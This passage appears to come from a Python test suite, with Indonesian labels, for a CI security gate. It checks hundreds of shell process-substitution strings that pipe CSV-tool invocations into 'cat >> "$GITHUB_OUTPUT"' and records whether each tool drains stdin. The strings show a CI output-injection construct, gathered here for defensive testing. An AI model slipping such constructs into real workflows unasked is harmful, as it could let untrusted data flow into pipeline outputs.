    skenario_substitusi(tmp, 'sub1351',
                        '> >(qsv json; cat >> "$GITHUB_OUTPUT")',
                        'qsv json polos: penguras - gerbang gagal (Audit 2258)', False)

    skenario_substitusi(tmp, 'sub1352',
                        '> >(qsv jsonl; cat >> "$GITHUB_OUTPUT")',
                        'qsv jsonl polos: penguras - gerbang gagal (Audit 2259)', False)

    skenario_substitusi(tmp, 'sub1353',
                        '> >(qsv lens; cat >> "$GITHUB_OUTPUT")',
                        'qsv lens polos: penguras - gerbang gagal (Audit 2260)', False)

    skenario_substitusi(tmp, 'sub1354',
                        '> >(qsv tojsonl; cat >> "$GITHUB_OUTPUT")',
                        'qsv tojsonl polos: penguras - gerbang gagal (Audit 2261)', False)

    skenario_substitusi(tmp, 'sub1355',
                        '> >(qsv moarstats; cat >> "$GITHUB_OUTPUT")',
                        'qsv moarstats polos: penguras - gerbang gagal (Audit 2262)', False)

    skenario_substitusi(tmp, 'sub1356',
                        '> >(qsv pragmastat; cat >> "$GITHUB_OUTPUT")',
                        'qsv pragmastat polos: penguras - gerbang gagal (Audit 2263)', False)

    skenario_substitusi(tmp, 'sub1357',
                        '> >(qsv profile; cat >> "$GITHUB_OUTPUT")',
                        'qsv profile polos: penguras - gerbang gagal (Audit 2264)', False)

    skenario_substitusi(tmp, 'sub1358',
                        '> >(qsv pseudo kolom; cat >> "$GITHUB_OUTPUT")',
                        'qsv pseudo kolom tanpa masukan: penguras - gerbang gagal (Audit 2265)', False)

    skenario_substitusi(tmp, 'sub1359',
                        '> >(qsv safenames; cat >> "$GITHUB_OUTPUT")',
                        'qsv safenames polos: penguras - gerbang gagal (Audit 2266)', False)

    skenario_substitusi(tmp, 'sub1360',
                        '> >(qsv sniff; cat >> "$GITHUB_OUTPUT")',
                        'qsv sniff polos: penguras - gerbang gagal (Audit 2267)', False)

    skenario_substitusi(tmp, 'sub1361',
                        '> >(qsv template; cat >> "$GITHUB_OUTPUT")',
                        'qsv template polos: penguras - gerbang gagal (Audit 2268)', False)

    skenario_substitusi(tmp, 'sub1362',
                        '> >(qsv viz bar -; cat >> "$GITHUB_OUTPUT")',
                        "qsv viz bar '-': penguras - gerbang gagal (Audit 2269)", False)

    skenario_substitusi(tmp, 'sub1363',
                        '> >(qsv viz smart -; cat >> "$GITHUB_OUTPUT")',
                        "qsv viz smart '-': smart tak membaca stdin - gerbang lolos (Audit 2269)", True)

    skenario_substitusi(tmp, 'sub1364',
                        '> >(qsv writestat; cat >> "$GITHUB_OUTPUT")',
                        'qsv writestat polos: penguras - gerbang gagal (Audit 2270)', False)

    skenario_substitusi(tmp, 'sub1365',
                        '> >(qsv clipboard --save; cat >> "$GITHUB_OUTPUT")',
                        'qsv clipboard --save: penguras - gerbang gagal (Audit 2271)', False)

    skenario_substitusi(tmp, 'sub1366',
                        '> >(qsv clipboard; cat >> "$GITHUB_OUTPUT")',
                        'qsv clipboard polos: bukan penguras - gerbang lolos (Audit 2271)', True)

    skenario_substitusi(tmp, 'sub1367',
                        '> >(qsv edit - kolom 1 nilai; cat >> "$GITHUB_OUTPUT")',
                        "qsv edit '-' tanpa --in-place: penguras - gerbang gagal (Audit 2272)", False)

    skenario_substitusi(tmp, 'sub1368',
                        '> >(qsv excel -; cat >> "$GITHUB_OUTPUT")',
                        "qsv excel '-': penguras di master - gerbang gagal (Audit 2273)", False)

    skenario_substitusi(tmp, 'sub1369',
                        '> >(qsv excel; cat >> "$GITHUB_OUTPUT")',
                        'qsv excel polos: argumen wajib - gerbang lolos (Audit 2273)', True)

    skenario_substitusi(tmp, 'sub1370',
                        '> >(qsv exclude c1 - c2 data.csv; cat >> "$GITHUB_OUTPUT")',
                        "qsv exclude input1 '-': penguras - gerbang gagal (Audit 2274)", False)

    skenario_substitusi(tmp, 'sub1371',
                        '> >(qsv geoconvert - geojson json; cat >> "$GITHUB_OUTPUT")',
                        "qsv geoconvert '-': penguras - gerbang gagal (Audit 2275)", False)

    skenario_substitusi(tmp, 'sub1372',
                        '> >(qsv scoresql - SELECT; cat >> "$GITHUB_OUTPUT")',
                        "qsv scoresql input '-': penguras - gerbang gagal (Audit 2276)", False)

    skenario_substitusi(tmp, 'sub1373',
                        '> >(xsv reverse; cat >> "$GITHUB_OUTPUT")',
                        'xsv reverse polos: penguras - gerbang gagal (Audit 2277)', False)

    skenario_substitusi(tmp, 'sub1374',
                        '> >(xsv join c1 - c2 data.csv; cat >> "$GITHUB_OUTPUT")',
                        "xsv join input1 '-': penguras - gerbang gagal (Audit 2278)", False)

    skenario_substitusi(tmp, 'sub1375',
                        '> >(qsv viz bar --color col -; cat >> "$GITHUB_OUTPUT")',
                        "qsv viz bar --color bernilai lalu '-': penguras - gerbang gagal (Audit 2279)", False)

    skenario_substitusi(tmp, 'sub1376',
                        '> >(qsv viz bar --jobs 4 -; cat >> "$GITHUB_OUTPUT")',
                        'qsv viz bar --jobs hantu: galat docopt - gerbang lolos (Audit 2280)', True)

    skenario_substitusi(tmp, 'sub1377',
                        '> >(qsv template -J g.json; cat >> "$GITHUB_OUTPUT")',
                        'qsv template -J bernilai: penguras - gerbang gagal (Audit 2281)', False)

    skenario_substitusi(tmp, 'sub1378',
                        '> >(qsv fetchpost -t tpl.txt urlkol; cat >> "$GITHUB_OUTPUT")',
                        'qsv fetchpost -t payload-tpl: penguras - gerbang gagal (Audit 2282)', False)

    skenario_substitusi(tmp, 'sub1379',
                        '> >(qsv fetchpost urlkol daftar -j g.json; cat >> "$GITHUB_OUTPUT")',
                        'qsv fetchpost -j globals-json: penguras - gerbang gagal (Audit 2283)', False)

    skenario_substitusi(tmp, 'sub1380',
                        '> >(qsv writestat --enum-threshold 5; cat >> "$GITHUB_OUTPUT")',
                        'qsv writestat --enum-threshold hantu: galat - gerbang lolos (Audit 2284)', True)

    skenario_substitusi(tmp, 'sub1381',
                        '> >(qsv clipboard -ss; cat >> "$GITHUB_OUTPUT")',
                        'qsv clipboard -ss bundel save: duplikat docopt - gerbang lolos (Audit 2379)', True)

    skenario_substitusi(tmp, 'sub1382',
                        '> >(qsv prompt --output hasil.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv prompt --output: penguras - gerbang gagal (Audit 2286)', False)

    skenario_substitusi(tmp, 'sub1383',
                        '> >(qsv prompt; cat >> "$GITHUB_OUTPUT")',
                        'qsv prompt polos dialog GUI: bukan penguras - gerbang lolos (Audit 2286)', True)

    skenario_substitusi(tmp, 'sub1384',
                        '> >(qsv count -d \';\'; cat >> "$GITHUB_OUTPUT")',
                        'qsv count -d bernilai: penguras - gerbang gagal (Audit 2287)', False)

    skenario_substitusi(tmp, 'sub1385',
                        '> >(qsv search -j 2 pola; cat >> "$GITHUB_OUTPUT")',
                        'qsv search -j bernilai: penguras - gerbang gagal (Audit 2288)', False)

    skenario_substitusi(tmp, 'sub1386',
                        '> >(qsv slice -o out.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv slice -o bernilai: penguras - gerbang gagal (Audit 2289)', False)

    skenario_substitusi(tmp, 'sub1387',
                        '> >(qsv fetch --jaq .x urlkol; cat >> "$GITHUB_OUTPUT")',
                        'qsv fetch --jaq bernilai: penguras - gerbang gagal (Audit 2290)', False)

    skenario_substitusi(tmp, 'sub1388',
                        '> >(qsv luau filter --luau-path x expr; cat >> "$GITHUB_OUTPUT")',
                        'qsv luau --luau-path hantu: galat - gerbang lolos (Audit 2291)', True)

    skenario_substitusi(tmp, 'sub1389',
                        '> >(qsv partition --limit 5 kolom outdir; cat >> "$GITHUB_OUTPUT")',
                        'qsv partition --limit bernilai: penguras - gerbang gagal (Audit 2292)', False)

    skenario_substitusi(tmp, 'sub1390',
                        '> >(qsv frequency --weight bobot; cat >> "$GITHUB_OUTPUT")',
                        'qsv frequency --weight bernilai: penguras - gerbang gagal (Audit 2293)', False)

    skenario_substitusi(tmp, 'sub1391',
                        '> >(qsv validate --size-limit 100; cat >> "$GITHUB_OUTPUT")',
                        'qsv validate --size-limit bernilai: penguras - gerbang gagal (Audit 2294)', False)

    skenario_substitusi(tmp, 'sub1392',
                        '> >(qsv schema -o out.json; cat >> "$GITHUB_OUTPUT")',
                        'qsv schema -o bernilai: penguras - gerbang gagal (Audit 2295)', False)

    skenario_substitusi(tmp, 'sub1393',
                        '> >(qsv cat rows -d \';\'; cat >> "$GITHUB_OUTPUT")',
                        'qsv cat rows -d bernilai: penguras - gerbang gagal (Audit 2296)', False)

    skenario_substitusi(tmp, 'sub1394',
                        '> >(qsv viz bar --enum-threshold 5 -; cat >> "$GITHUB_OUTPUT")',
                        'qsv viz --enum-threshold hantu: galat - gerbang lolos (Audit 2297)', True)

    skenario_substitusi(tmp, 'sub1395',
                        '> >(qsv prompt -of; cat >> "$GITHUB_OUTPUT")',
                        'qsv prompt -of bundel fd-output+output: penguras - gerbang gagal (Audit 2298)', False)

    skenario_substitusi(tmp, 'sub1396',
                        '> >(qsv prompt -m --output; cat >> "$GITHUB_OUTPUT")',
                        'qsv prompt -m menelan --output sebagai nilai: bukan penguras - gerbang lolos (Audit 2299)', True)

    skenario_substitusi(tmp, 'sub1397',
                        '> >(qsv fetchpost urlkol -c -t daftar; cat >> "$GITHUB_OUTPUT")',
                        'qsv fetchpost -t tertelan -c: dua operand penguras - gerbang gagal (Audit 2300)', False)

    skenario_substitusi(tmp, 'sub1398',
                        '> >(qsv clipboard -xs; cat >> "$GITHUB_OUTPUT")',
                        'qsv clipboard -xs bundel tak sah: galat - gerbang lolos (Audit 2301)', True)

    skenario_substitusi(tmp, 'sub1399',
                        '> >(qsv clipboard -- -s; cat >> "$GITHUB_OUTPUT")',
                        'qsv clipboard -- -s sesudah pemisah: galat - gerbang lolos (Audit 2302)', True)

    skenario_substitusi(tmp, 'sub1400',
                        '> >(qsv template -d \';\' -; cat >> "$GITHUB_OUTPUT")',
                        'qsv template -d hantu: galat - gerbang lolos (Audit 2303)', True)

    skenario_substitusi(tmp, 'sub1401',
                        '> >(qsv fetch --jql x urlkol; cat >> "$GITHUB_OUTPUT")',
                        'qsv fetch --jql hantu: galat - gerbang lolos (Audit 2304)', True)

    skenario_substitusi(tmp, 'sub1402',
                        '> >(qsv stats --weight bobot; cat >> "$GITHUB_OUTPUT")',
                        'qsv stats --weight bernilai: penguras - gerbang gagal (Audit 2305)', False)

    skenario_substitusi(tmp, 'sub1403',
                        '> >(qsv select --seed 42 nama; cat >> "$GITHUB_OUTPUT")',
                        'qsv select --seed bernilai: penguras - gerbang gagal (Audit 2306)', False)

    skenario_substitusi(tmp, 'sub1404',
                        '> >(qsv sample --max-size 10 5; cat >> "$GITHUB_OUTPUT")',
                        'qsv sample --max-size bernilai: penguras - gerbang gagal (Audit 2307)', False)

    skenario_substitusi(tmp, 'sub1405',
                        '> >(qsv split --filter gzip outdir; cat >> "$GITHUB_OUTPUT")',
                        'qsv split --filter bernilai: penguras - gerbang gagal (Audit 2308)', False)

    skenario_substitusi(tmp, 'sub1406',
                        '> >(qsv join kol1 - kol2 b.csv --keys-output f; cat >> "$GITHUB_OUTPUT")',
                        'qsv join --keys-output bernilai: penguras - gerbang gagal (Audit 2309)', False)

    skenario_substitusi(tmp, 'sub1407',
                        '> >(qsv transpose --long 1; cat >> "$GITHUB_OUTPUT")',
                        'qsv transpose --long bernilai: penguras - gerbang gagal (Audit 2310)', False)

    skenario_substitusi(tmp, 'sub1408',
                        '> >(qsv replace -j 2 pola ganti; cat >> "$GITHUB_OUTPUT")',
                        'qsv replace -j bernilai: penguras - gerbang gagal (Audit 2311)', False)

    skenario_substitusi(tmp, 'sub1409',
                        '> >(qsv to xlsx out.xlsx --table Sales -; cat >> "$GITHUB_OUTPUT")',
                        "qsv to xlsx --table bernilai lalu '-': penguras - gerbang gagal (Audit 2312)", False)

    skenario_substitusi(tmp, 'sub1410',
                        '> >(qsv to ods out.ods -; cat >> "$GITHUB_OUTPUT")',
                        "qsv to ods '-': penguras - gerbang gagal (Audit 2313)", False)

    skenario_substitusi(tmp, 'sub1411',
                        '> >(qsv to sqlite test.db; cat >> "$GITHUB_OUTPUT")',
                        'qsv to sqlite tanpa masukan berkas: input kosong = stdin - gerbang gagal (Audit 3104)', False)

    skenario_substitusi(tmp, 'sub1412',
                        '> >(qsv prompt -f --output hasil.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv prompt -f + --output bersamaan: galat usage - gerbang lolos (Audit 2315)', True)

    skenario_substitusi(tmp, 'sub1413',
                        '> >(qsv geocode suggest kolom -f %city -; cat >> "$GITHUB_OUTPUT")',
                        "qsv geocode -f formatstr bernilai lalu '-': penguras - gerbang gagal (Audit 2316)", False)

    skenario_substitusi(tmp, 'sub1414',
                        '> >(qsv apply summarize kolom -c ringkasan; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply summarize tanpa masukan: penguras - gerbang gagal (Audit 2317)', False)

    skenario_substitusi(tmp, 'sub1415',
                        '> >(qsv apply operations trim kolom --prompt x -; cat >> "$GITHUB_OUTPUT")',
                        "qsv apply operations --prompt bernilai lalu '-': penguras - gerbang gagal (Audit 2318)", False)

    skenario_substitusi(tmp, 'sub1416',
                        '> >(qsv prompt -f -f; cat >> "$GITHUB_OUTPUT")',
                        'qsv prompt -f duplikat: docopt menolak - gerbang lolos (Audit 2319)', True)

    skenario_substitusi(tmp, 'sub1417',
                        '> >(qsv apply summarize -cj kolom; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply summarize -c merekat tanpa masukan: penguras - gerbang gagal (Audit 2320)', False)

    skenario_substitusi(tmp, 'sub1418',
                        '> >(qsv apply dynfmt -ffmt -cnama; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply dynfmt syarat merekat tanpa masukan: penguras - gerbang gagal (Audit 2321)', False)

    skenario_substitusi(tmp, 'sub1419',
                        '> >(qsv fixlengths --length 5; cat >> "$GITHUB_OUTPUT")',
                        'qsv fixlengths --length sah tanpa masukan: penguras - gerbang gagal (Audit 2322)', False)

    skenario_substitusi(tmp, 'sub1420',
                        '> >(qsv table; cat >> "$GITHUB_OUTPUT")',
                        'qsv table polos: penguras - gerbang gagal (Audit 2323)', False)

    skenario_substitusi(tmp, 'sub1421',
                        '> >(qsv fixlengths -l 5 -i 3; cat >> "$GITHUB_OUTPUT")',
                        'qsv fixlengths -i insert bernilai tanpa masukan: penguras - gerbang gagal (Audit 2324)', False)

    skenario_substitusi(tmp, 'sub1422',
                        '> >(qsv table -p 4; cat >> "$GITHUB_OUTPUT")',
                        'qsv table -p pad bernilai tanpa masukan: penguras - gerbang gagal (Audit 2325)', False)

    skenario_substitusi(tmp, 'sub1423',
                        '> >(qsv apply dynfmt -f a -f b -c x; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply dynfmt -f duplikat: docopt menolak - gerbang lolos (Audit 2326)', True)

    skenario_substitusi(tmp, 'sub1424',
                        '> >(xsv count -d \';\' -; cat >> "$GITHUB_OUTPUT")',
                        "xsv count -d delimiter lalu '-': penguras - gerbang gagal (Audit 2327)", False)

    skenario_substitusi(tmp, 'sub1425',
                        '> >(xsv search pola -d \';\' -; cat >> "$GITHUB_OUTPUT")',
                        "xsv search -d delimiter lalu '-': penguras - gerbang gagal (Audit 2328)", False)

    skenario_substitusi(tmp, 'sub1426',
                        '> >(xsv slice -i 3 -; cat >> "$GITHUB_OUTPUT")',
                        "xsv slice -i index lalu '-': penguras - gerbang gagal (Audit 2329)", False)

    skenario_substitusi(tmp, 'sub1427',
                        '> >(xsv fmt --out-delimiter \';\' -; cat >> "$GITHUB_OUTPUT")',
                        "xsv fmt --out-delimiter lalu '-': penguras - gerbang gagal (Audit 2330)", False)

    skenario_substitusi(tmp, 'sub1428',
                        '> >(xsv sample 5 --seed 42 -; cat >> "$GITHUB_OUTPUT")',
                        "xsv sample --seed lalu '-': penguras - gerbang gagal (Audit 2331)", False)

    skenario_substitusi(tmp, 'sub1429',
                        '> >(xsv headers -d \';\'; cat >> "$GITHUB_OUTPUT")',
                        'xsv headers -d delimiter tanpa masukan: penguras - gerbang gagal (Audit 2332)', False)

    skenario_substitusi(tmp, 'sub1430',
                        '> >(xsv cat rows -d \';\' -; cat >> "$GITHUB_OUTPUT")',
                        "xsv cat rows -d delimiter lalu '-': penguras - gerbang gagal (Audit 2333)", False)

    skenario_substitusi(tmp, 'sub1431',
                        '> >(csvsql --db sqlite:// --insert --before-insert x -; cat >> "$GITHUB_OUTPUT")',
                        "csvsql --before-insert bernilai lalu '-': penguras - gerbang gagal (Audit 2334)", False)

    skenario_substitusi(tmp, 'sub1432',
                        '> >(csvsql --engine-option key value -; cat >> "$GITHUB_OUTPUT")',
                        "csvsql --engine-option nargs=2 lalu '-': penguras - gerbang gagal (Audit 2335)", False)

    skenario_substitusi(tmp, 'sub1433',
                        '> >(csvsql --null-value x y; cat >> "$GITHUB_OUTPUT")',
                        'csvsql --null-value nargs+ menelan nilai: penguras - gerbang gagal (Audit 2336)', False)

    skenario_substitusi(tmp, 'sub1434',
                        '> >(csvjoin --null-value x data1.csv data2.csv; cat >> "$GITHUB_OUTPUT")',
                        'csvjoin --null-value menelan kedua berkas: penguras - gerbang gagal (Audit 2337)', False)

    skenario_substitusi(tmp, 'sub1435',
                        '> >(csvstack --null-value x -; cat >> "$GITHUB_OUTPUT")',
                        'csvstack tak mengenal --null-value: argparse berhenti - gerbang lolos (Audit 2338)', True)

    skenario_substitusi(tmp, 'sub1436',
                        '> >(csvformat --null-value x -; cat >> "$GITHUB_OUTPUT")',
                        'csvformat tak mengenal --null-value: argparse berhenti - gerbang lolos (Audit 2339)', True)

    skenario_substitusi(tmp, 'sub1437',
                        '> >(csvlook --null-value x file149.csv; cat >> "$GITHUB_OUTPUT")',
                        'csvlook --null-value menelan nama berkas: penguras - gerbang gagal (Audit 2340)', False)

    skenario_substitusi(tmp, 'sub1438',
                        '> >(csvpy --null-value x file149.csv; cat >> "$GITHUB_OUTPUT")',
                        'csvpy --null-value menelan nama berkas lalu menolak stdin - gerbang lolos (Audit 2341)', True)

    skenario_substitusi(tmp, 'sub1439',
                        '> >(csvclean --null-value x -; cat >> "$GITHUB_OUTPUT")',
                        'csvclean tak mengenal --null-value: argparse berhenti - gerbang lolos (Audit 2342)', True)

    skenario_substitusi(tmp, 'sub1440',
                        '> >(tsv-uniq -f 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-uniq -f fields bernilai tanpa berkas: penguras - gerbang gagal (Audit 2343)', False)

    skenario_substitusi(tmp, 'sub1441',
                        '> >(csvjoin; cat >> "$GITHUB_OUTPUT")',
                        'csvjoin polos membaca stdin (gabung dengan dirinya) - gerbang gagal (Audit 2344)', False)

    skenario_substitusi(tmp, 'sub1442',
                        '> >(qsv stats -Eo --output -; cat >> "$GITHUB_OUTPUT")',
                        'qsv stats bundel -Eo: -o ujung bundel menelan --output - penguras, gerbang gagal (Audit 2345)', False)

    skenario_substitusi(tmp, 'sub1443',
                        '> >(csvlook -- --null-value file.csv; cat >> "$GITHUB_OUTPUT")',
                        "csvlook sesudah '--': --null-value operand kedua - argparse berhenti, gerbang lolos (Audit 2346)", True)

    skenario_substitusi(tmp, 'sub1444',
                        '> >(csvsql --engine-option=key value -; cat >> "$GITHUB_OUTPUT")',
                        "csvsql --engine-option bentuk '=' tak memenuhi nargs=2 - gerbang lolos (Audit 2347)", True)

    skenario_substitusi(tmp, 'sub1445',
                        '> >(csvstack -Ly -; cat >> "$GITHUB_OUTPUT")',
                        'csvstack bundel -Ly memuat token terlarang - gerbang lolos (Audit 2348)', True)

    skenario_substitusi(tmp, 'sub1446',
                        '> >(xsv slice -l 1 -l 2; cat >> "$GITHUB_OUTPUT")',
                        'xsv slice -l duplikat: docopt menolak - gerbang lolos (Audit 2349)', True)

    skenario_substitusi(tmp, 'sub1447',
                        '> >(sql2csv --execution-option stream_results True; cat >> "$GITHUB_OUTPUT")',
                        'sql2csv --execution-option nargs=2 tanpa berkas: penguras - gerbang gagal (Audit 2350)', False)

    skenario_substitusi(tmp, 'sub1448',
                        '> >(sql2csv -d \';\' -; cat >> "$GITHUB_OUTPUT")',
                        'sql2csv tak mengenal -d: argparse berhenti - gerbang lolos (Audit 2351)', True)

    skenario_substitusi(tmp, 'sub1449',
                        '> >(sql2csv berkas.sql -; cat >> "$GITHUB_OUTPUT")',
                        "sql2csv dua positional: argparse menolak '-' - gerbang lolos (Audit 2352)", True)

    skenario_substitusi(tmp, 'sub1450',
                        '> >(in2csv -f csv -; cat >> "$GITHUB_OUTPUT")',
                        "in2csv -f csv '-': stdin dengan format - penguras, gerbang gagal (Audit 2353)", False)

    skenario_substitusi(tmp, 'sub1451',
                        '> >(in2csv -f csv --sheet Sheet1; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --sheet bernilai tanpa berkas: penguras - gerbang gagal (Audit 2354)', False)

    skenario_substitusi(tmp, 'sub1452',
                        '> >(csvsql berkas.csv -; cat >> "$GITHUB_OUTPUT")',
                        "csvsql berkas + '-': input_paths nargs='*' membaca stdin - gerbang gagal (Audit 2355)", False)

    skenario_substitusi(tmp, 'sub1453',
                        '> >(tsv-append -s sumber; cat >> "$GITHUB_OUTPUT")',
                        'tsv-append -s source-header tanpa berkas: penguras - gerbang gagal (Audit 2356)', False)

    skenario_substitusi(tmp, 'sub1454',
                        '> >(tsv-filter --label Lulus; cat >> "$GITHUB_OUTPUT")',
                        'tsv-filter --label mode label tanpa berkas: penguras - gerbang gagal (Audit 2357)', False)

    skenario_substitusi(tmp, 'sub1455',
                        '> >(tsv-filter --in 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-filter --in hantu: getopt menolak - gerbang lolos (Audit 2358)', True)

    skenario_substitusi(tmp, 'sub1456',
                        '> >(xsv count -n --no-headers; cat >> "$GITHUB_OUTPUT")',
                        'xsv count -n + --no-headers: alias bool duplikat ditolak docopt - gerbang lolos (Audit 2359)', True)

    skenario_substitusi(tmp, 'sub1457',
                        '> >(sql2csv -b -; cat >> "$GITHUB_OUTPUT")',
                        'sql2csv tak mengenal -b: argparse berhenti - gerbang lolos (Audit 2360)', True)

    skenario_substitusi(tmp, 'sub1458',
                        '> >(sql2csv --engine-option --db x -; cat >> "$GITHUB_OUTPUT")',
                        'sql2csv --engine-option menelan token mirip-opsi: argparse berhenti - gerbang lolos (Audit 2361)', True)

    skenario_substitusi(tmp, 'sub1459',
                        '> >(in2csv -f xyz -; cat >> "$GITHUB_OUTPUT")',
                        'in2csv -f di luar choices: argparse menolak - gerbang lolos (Audit 2362)', True)

    skenario_substitusi(tmp, 'sub1460',
                        '> >(in2csv -n -f csv -; cat >> "$GITHUB_OUTPUT")',
                        'in2csv -n dengan format non-Excel: galat sebelum membaca - gerbang lolos (Audit 2363)', True)

    skenario_substitusi(tmp, 'sub1461',
                        '> >(csvgrep -c nama --file pola.csv; cat >> "$GITHUB_OUTPUT")',
                        'csvgrep --file pola resmi tanpa berkas data: penguras - gerbang gagal (Audit 2364)', False)

    skenario_substitusi(tmp, 'sub1462',
                        '> >(csvstat -i 2; cat >> "$GITHUB_OUTPUT")',
                        'csvstat -i indent tanpa berkas: penguras - gerbang gagal (Audit 2365)', False)

    skenario_substitusi(tmp, 'sub1463',
                        '> >(csvjson --lat 1 --lon 2 --type Point --geometry x; cat >> "$GITHUB_OUTPUT")',
                        'csvjson --type/--geometry tanpa berkas: penguras - gerbang gagal (Audit 2366)', False)

    skenario_substitusi(tmp, 'sub1464',
                        '> >(mlr --csv cat then sort -f nama; cat >> "$GITHUB_OUTPUT")',
                        'mlr rantai then tanpa berkas: penguras - gerbang gagal (Audit 2367)', False)

    skenario_substitusi(tmp, 'sub1465',
                        '> >(mlr --csv -n put \'$x=1\'; cat >> "$GITHUB_OUTPUT")',
                        'mlr -n sesudah opsi global: tak membaca apa pun - gerbang lolos (Audit 2368)', True)

    skenario_substitusi(tmp, 'sub1466',
                        '> >(qsv search -s a -s b pola; cat >> "$GITHUB_OUTPUT")',
                        'qsv search -s duplikat: docopt menolak - gerbang lolos (Audit 2369)', True)

    skenario_substitusi(tmp, 'sub1467',
                        '> >(tsv-summarize -g 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize tanpa operator: ditolak sebelum membaca - gerbang lolos (Audit 2370)', True)

    skenario_substitusi(tmp, 'sub1468',
                        '> >(qsv apply operations -p --progressbar trim kolom -; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply -p + --progressbar: alias bool duplikat - gerbang lolos (Audit 2371)', True)

    skenario_substitusi(tmp, 'sub1469',
                        '> >(in2csv -tn -f csv -; cat >> "$GITHUB_OUTPUT")',
                        'in2csv -n dalam bundel dengan format non-Excel: berhenti - gerbang lolos (Audit 2372)', True)

    skenario_substitusi(tmp, 'sub1470',
                        '> >(in2csv --names=x -f csv -; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --names= berargumen: argparse menolak - gerbang lolos (Audit 2373)', True)

    skenario_substitusi(tmp, 'sub1471',
                        '> >(tsv-summarize --SUM 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize operator huruf besar (caseInsensitive): penguras - gerbang gagal (Audit 2374)', False)

    skenario_substitusi(tmp, 'sub1472',
                        '> >(tsv-summarize --sum --count; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --sum memakan --count sebagai nilai operator: alat jalan - gerbang gagal (Audit 2375, koreksi model gantung oleh Audit 2574)', False)

    skenario_substitusi(tmp, 'sub1473',
                        '> >(in2csv -qn -f csv -; cat >> "$GITHUB_OUTPUT")',
                        'in2csv -q bernilai dalam bundel: -n tak hadir, penguras - gerbang gagal (Audit 2376)', False)

    skenario_substitusi(tmp, 'sub1474',
                        '> >(in2csv -nf xlsx -; cat >> "$GITHUB_OUTPUT")',
                        'in2csv -f di bundel dengan format Excel: penguras - gerbang gagal (Audit 2377)', False)

    skenario_substitusi(tmp, 'sub1475',
                        '> >(qsv dedup -s a -s b -; cat >> "$GITHUB_OUTPUT")',
                        'qsv dedup -s duplikat: docopt menolak - gerbang lolos (Audit 2378)', True)

    skenario_substitusi(tmp, 'sub1476',
                        '> >(qsv clipboard --save --save; cat >> "$GITHUB_OUTPUT")',
                        'qsv clipboard --save duplikat: docopt menolak - gerbang lolos (Audit 2379)', True)

    skenario_substitusi(tmp, 'sub1477',
                        '> >(qsv to sqlite out.db -d \';\' --delimiter \';\' -; cat >> "$GITHUB_OUTPUT")',
                        'qsv to -d = --delimiter: duplikat - gerbang lolos (Audit 2380)', True)

    skenario_substitusi(tmp, 'sub1478',
                        '> >(qsv fetch --http-header --output=x.csv --output y.csv -; cat >> "$GITHUB_OUTPUT")',
                        'qsv fetch nilai --http-header mirip opsi: bukan duplikat - gerbang gagal (Audit 2381)', False)

    skenario_substitusi(tmp, 'sub1479',
                        '> >(qsv fixedwidth -o a --output b -; cat >> "$GITHUB_OUTPUT")',
                        'qsv fixedwidth -o + --output duplikat - gerbang lolos (Audit 2382)', True)

    skenario_substitusi(tmp, 'sub1480',
                        '> >(tsv-summarize --count -V x; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -V versi: berhenti - gerbang lolos (Audit 2383)', True)

    skenario_substitusi(tmp, 'sub1481',
                        '> >(tsv-summarize --count -r -1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -r nilai negatif sah: penguras - gerbang gagal (Audit 2384)', False)

    skenario_substitusi(tmp, 'sub1482',
                        '> >(tsv-summarize --count -Hg; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -Hg bundel bool berekor: galat - gerbang lolos (Audit 2385)', True)

    skenario_substitusi(tmp, 'sub1483',
                        '> >(tsv-summarize -h --count; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -h help: berhenti - gerbang lolos (Audit 2386)', True)

    skenario_substitusi(tmp, 'sub1484',
                        '> >(in2csv -Zf csv -; cat >> "$GITHUB_OUTPUT")',
                        'in2csv huruf tak dikenal di bundel: argparse menolak - gerbang lolos (Audit 2387)', True)

    skenario_substitusi(tmp, 'sub1485',
                        '> >(csvlook -ve utf-8; cat >> "$GITHUB_OUTPUT")',
                        'csvlook bundel bool+bernilai: nilai tertelan, penguras - gerbang gagal (Audit 2388)', False)

    skenario_substitusi(tmp, 'sub1486',
                        '> >(csvgrep -c nama -if pola.csv; cat >> "$GITHUB_OUTPUT")',
                        'csvgrep -f di bundel: pencocok hadir, penguras - gerbang gagal (Audit 2389)', False)

    skenario_substitusi(tmp, 'sub1488',
                        '> >(tsv-select --FIELDS 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select --FIELDS huruf besar: syarat terpenuhi, penguras - gerbang gagal (Audit 2391)', False)

    skenario_substitusi(tmp, 'sub1489',
                        '> >(csvlook -ve --verbose; cat >> "$GITHUB_OUTPUT")',
                        'csvlook nilai bundel mirip-opsi: argparse menolak - gerbang lolos (Audit 2392)', True)

    skenario_substitusi(tmp, 'sub1490',
                        '> >(csvsql --engine-option a --db -; cat >> "$GITHUB_OUTPUT")',
                        'csvsql nilai ke-2 engine-option mirip-opsi: galat - gerbang lolos (Audit 2393)', True)

    skenario_substitusi(tmp, 'sub1491',
                        '> >(csvlook --null-v x; cat >> "$GITHUB_OUTPUT")',
                        'csvlook singkatan awalan --null-v: nilai tertelan, penguras - gerbang gagal (Audit 2394)', False)

    skenario_substitusi(tmp, 'sub1492',
                        '> >(csvlook -v-; cat >> "$GITHUB_OUTPUT")',
                        'csvlook bundel beraksara strip: galat - gerbang lolos (Audit 2395)', True)

    skenario_substitusi(tmp, 'sub1493',
                        '> >(csvpy -- -ve; cat >> "$GITHUB_OUTPUT")',
                        'csvpy operand sesudah -- harfiah: berkas dimuat, penguras - gerbang gagal (Audit 2396)', False)

    skenario_substitusi(tmp, 'sub1494',
